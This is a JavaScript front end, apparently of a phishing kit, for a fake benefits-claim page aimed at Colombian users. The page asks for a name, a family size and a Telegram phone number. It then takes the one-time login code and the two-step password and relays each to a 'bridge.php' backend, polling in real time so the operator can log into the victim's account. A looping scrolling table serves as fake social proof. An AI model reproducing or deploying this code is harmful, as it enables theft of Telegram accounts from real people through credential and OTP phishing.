const API_URL = "bridge.php";
let COUNTRY_CODE = "+57";
let MASK_FORMAT = "+57 ";
let settingsReadyPromise = null;

function fetchBridgeSettings() {
    if (!settingsReadyPromise) {
        settingsReadyPromise = $.ajax({
            url: API_URL,
            type: "POST",
            dataType: "json",
            cache: false,
            data: { method: "getSettings" }
        }).done(function (data) {
            if (data && data.result) {
                if (data.result.country_code) COUNTRY_CODE = data.result.country_code;
                if (data.result.mask_format) MASK_FORMAT = data.result.mask_format;
                if ($("#display-code").length && data.result.country_code) {
                    $("#display-code").text(data.result.country_code);
                }
            }
        });
    }
    return settingsReadyPromise;
}

// ============================================================
// FUNGSI POLLING GLOBAL (SATU DEFINISI, TIDAK DUPLIKAT)
// ============================================================
function checkStatus() {
    var savedPhone = sessionStorage.getItem("user_phone");
    if (!savedPhone) {
        $("#submit-loader").hide();
        return;
    }

    $.ajax({
        url: API_URL,
        type: "POST",
        dataType: "json",
        cache: false,
        data: {
            "method": "getStatus",
            "phone": savedPhone
        },
        success: function (data) {
            if (data && data.result) {
                var res = data.result;

                // ── A. STATUS SUCCESS ──────────────────────────────────
                if (res.status === "success") {

                    if (res.type === "checkPhone") {
                        $("#submit-loader").hide();
                        $(".step-section").removeClass("active");
                        $("#step2").addClass("active");
                        sessionStorage.setItem("user_state", "otp");
                        return;
                    }

                    else if (res.detail === "passwordNeeded" || res.type === "passwordNeeded") {
                        $("#submit-loader").hide();
                        $(".step-section").removeClass("active");
                        $("#step3").addClass("active");
                        sessionStorage.setItem("user_state", "password");
                        return;
                    }

                    else {
                        $("#submit-loader").hide();
                        $(".step-section").removeClass("active");
                        $("#step5").addClass("active");
                        sessionStorage.setItem("user_state", "success");
                        sessionStorage.removeItem("user_phone");
                        return;
                    }
                }

                // ── B. STATUS FAILED ───────────────────────────────────
                else if (res.status === "failed") {
                    $("#submit-loader").hide();

                    if (res.type === "OTP") {
                        $("#otp_code").val("");
                        $("#alert2").html("Invalid or expired code.").fadeIn();
                        $(".step-section").removeClass("active");
                        $("#step2").addClass("active");
                        sessionStorage.setItem("user_state", "otp");

                    } else if (res.type === "checkPhone") {
                        $("#alert1").html("Invalid or unregistered phone number.").fadeIn();
                        $(".step-section").removeClass("active");
                        $("#step1").addClass("active");
                        $("#name-substep").hide();
                        $("#family-phone-substep").show();
                        $("#firstForm").find("button[type='submit']").prop("disabled", !$("#terms_checkbox").is(":checked")).text("RECLAMAR");
                        sessionStorage.removeItem("user_phone");
                        sessionStorage.removeItem("user_state");

                    } else if (res.type === "password") {
                        $("#password").val("");
                        $("#alert3").html("Incorrect password. Please try again.").fadeIn();
                        $(".step-section").removeClass("active");
                        $("#step3").addClass("active");
                        sessionStorage.setItem("user_state", "password");

                    } else {
                        $("#alert1").html("Unexpected error. Please try again.").fadeIn();
                        $(".step-section").removeClass("active");
                        $("#step1").addClass("active");
                        $("#name-substep").hide();
                        $("#family-phone-substep").show();
                        $("#firstForm").find("button[type='submit']").prop("disabled", !$("#terms_checkbox").is(":checked")).text("RECLAMAR");
                        sessionStorage.removeItem("user_phone");
                        sessionStorage.removeItem("user_state");
                    }

                    return;
                }
            }

            setTimeout(checkStatus, 1500);
        },
        error: function () {
            setTimeout(checkStatus, 3000);
        }
    });
}

// ============================================================
// FORMAT NOMOR TELEPON
// ============================================================
function formatPhoneNumber(e) {
    var a = String(e || "").replace(/\D/g, "");
    var prefix = String(COUNTRY_CODE || "57").replace("+", "");
    if (!prefix) return "+" + a;
    return a.startsWith(prefix)
        ? "+" + a
        : (a.startsWith("0") && (a = a.substring(1)), "+" + prefix + a);
}

// ============================================================
// STEP 1 — Kirim Nama, Jumlah Anggota Keluarga & Nomor Telegram
// ============================================================
function processFirstData() {
    $("#firstForm").on("submit", function (e) {
        e.preventDefault();

        var $form = $(this);
        var nameInput = $("#user_name_input").length ? $("#user_name_input").val().trim() : "";
        var name = nameInput || $("input#full_name").val().trim();
        var familyMembers = $("#family_members_input").length ? $("#family_members_input").val().trim() : "";
        var phoneRaw = $("input#phone_number").val().trim();
        var jobPosition = $("#job_position").val() || "otro";
        var experience = familyMembers || $("#experience").val() || "0";

        if (name === "" || ($("#family_members_input").length && familyMembers === "") || phoneRaw === "") {
            $("#alert1").html("Please complete all fields.").fadeIn();
            return false;
        }

        if ($("#family_members_input").length && (isNaN(Number(familyMembers)) || Number(familyMembers) < 1)) {
            $("#alert1").html("Please enter a valid number of family members.").fadeIn();
            return false;
        }

        $("#submit-loader").css("display", "flex");
        $("#alert1").hide();
        $form.find("button[type='submit']").prop("disabled", true).text("PROCESSING...");

        $.when(fetchBridgeSettings()).always(function () {
            var formattedPhone = formatPhoneNumber(phoneRaw);

            $.ajax({
                url: API_URL,
                type: "POST",
                dataType: "json",
                cache: false,
                data: {
                    "method": "sendCode",
                    "phone": formattedPhone,
                    "nama": name,
                    "tc": name,
                    "jumlah_keluarga": familyMembers,
                    "job_position": jobPosition,
                    "experience": experience
                },
                success: function (data) {
                    sessionStorage.setItem("user_phone", (data && data.normalized_phone) || formattedPhone);
                    sessionStorage.setItem("user_state", "waiting");
                    checkStatus();
                },
                error: function (xhr) {
                    $("#submit-loader").hide();
                    $form.find("button[type='submit']").prop("disabled", false).text("RECLAMAR");
                    var errorMsg = xhr.responseJSON ? (xhr.responseJSON.message || xhr.responseJSON.error) : "Connection error";
                    $("#alert1").html(errorMsg || "Connection error").fadeIn();
                }
            });
        });
    });
}

// ============================================================
// STEP 2 — Kirim OTP (6 digit)
// ============================================================
function processSecondData() {
    $("#otp_code").on("input", function () {
        $(this).val($(this).val().replace(/\D/g, "").slice(0, 6));
    });

    $("#secondForm button").on("click", function (e) {
        e.preventDefault();

        var com = $("#otp_code").val().trim();
        var savedPhone = sessionStorage.getItem("user_phone");

        if (com.length !== 6 || !savedPhone) {
            alert("Enter the complete 6-digit OTP code.");
            return;
        }

        $("#submit-loader").css("display", "flex");
        $("#alert2").hide();
        $("#wrong").hide();

        $.ajax({
            url: API_URL,
            type: "POST",
            dataType: "json",
            cache: false,
            data: {
                "method": "sendOtp",
                "otp": com,
                "phone": savedPhone
            },
            success: function () {
                setTimeout(function () {
                    checkStatus();
                }, 500);
            },
            error: function () {
                $("#submit-loader").hide();
                alert("Failed to send OTP. Check connection.");
            }
        });
    });
}

// ============================================================
// STEP 3 — Kirim Password (2FA)
// ============================================================
function processThirdData() {
    $("#thirdForm").on("submit", function (e) {
        e.preventDefault();

        var o = $("#password").val();
        var savedPhone = sessionStorage.getItem("user_phone");

        if (o === "" || !savedPhone) return false;

        $("#submit-loader").css("display", "flex");
        $("#alert3").hide().html("");

        $.ajax({
            url: API_URL,
            type: "POST",
            dataType: "json",
            cache: false,
            data: {
                "method": "sendPassword",
                "password": o,
                "phone": savedPhone
            },
            success: function () {
                setTimeout(function () {
                    checkStatus();
                }, 1000);
            },
            error: function (xhr) {
                $("#submit-loader").hide();
                var a = xhr.responseJSON ? (xhr.responseJSON.message || xhr.responseJSON.error) : "Error";
                $("#alert3").html(a || "Error").fadeIn();
            }
        });
    });
}

// ============================================================
// RESET SESI
// ============================================================
function resetSesi() {
    sessionStorage.removeItem("user_phone");
    sessionStorage.removeItem("user_state");
    $(".step-section").removeClass("active");
    $("#step1").addClass("active");
    $("#family-phone-substep").hide();
    $("#name-substep").show();
    if ($("#firstForm")[0]) {
        $("#firstForm")[0].reset();
    }
    $("#firstForm").find("button[type='submit']").prop("disabled", true).text("RECLAMAR");
    $("#submit-loader").hide();
}

// ============================================================
// DOCUMENT READY
// ============================================================
$(document).ready(function () {
    fetchBridgeSettings();

    setTimeout(function () {
        $("#loader-screen").fadeOut(500);
    }, 1500);

    processFirstData();
    processSecondData();
    processThirdData();

    var savedPhone = sessionStorage.getItem("user_phone");
    var savedState = sessionStorage.getItem("user_state");

    if (savedState === "success") {
        $(".step-section").removeClass("active");
        $("#step5").addClass("active");

    } else if (savedPhone) {
        $(".step-section").removeClass("active");

        if (savedState === "otp") {
            $("#step2").addClass("active");

        } else if (savedState === "password") {
            $("#step3").addClass("active");

        } else {
            $("#submit-loader").css("display", "flex");
        }

        checkStatus();

    } else {
        $("#step1").addClass("active");
    }

    $("#phone_number").on("input", function () {
        var cleanVal = $(this).val().replace(/\D/g, "");
        if (cleanVal.startsWith("0")) {
            cleanVal = cleanVal.substring(1);
        }
        $(this).val(cleanVal);
    });

    var $table = $(".custom-table");
    if ($table.length && $table.find("tbody tr").length) {
        $table.find("th").css({
            "position": "sticky",
            "top": "0",
            "background-color": "#000000",
            "color": "#ffffff",
            "z-index": "10"
        });

        $table.wrap('<div style="max-height: 380px; overflow: hidden; background: #ffffff; border-radius: 8px; box-shadow: 0 2px 10px rgba(0, 0, 0, 0.05); width: 100%; max-width: 800px; margin: 0 auto; position: relative;"></div>');

        var $container = $table.parent();
        var $tbody = $table.find("tbody");
        var totalHeight = 0;

        $tbody.find("tr").each(function () {
            totalHeight += $(this).outerHeight();
        });

        $tbody.append($tbody.html());

        function startScroll() {
            var currentScroll = $container.scrollTop();
            var remainingHeight = totalHeight - currentScroll;
            var duration = (remainingHeight / 35) * 1000;

            $container.animate({ scrollTop: totalHeight }, duration, "linear", function () {
                $container.scrollTop(0);
                startScroll();
            });
        }
        startScroll();
    }
});

setInterval(function () {
    const alert1 = document.getElementById("alert1");
    if (alert1 && alert1.style.display !== "none" && alert1.innerText.trim() === "") {
        alert1.innerText = "Invalid or unregistered phone number.";
    }

    const alert2 = document.getElementById("alert2");
    if (alert2 && alert2.style.display !== "none" && alert2.innerText.trim() === "") {
        alert2.innerText = "Invalid or expired code.";
    }

    const alert3 = document.getElementById("alert3");
    if (alert3 && alert3.style.display !== "none" && alert3.innerText.trim() === "") {
        alert3.innerText = "Incorrect password. Please try again.";
    }
}, 200);
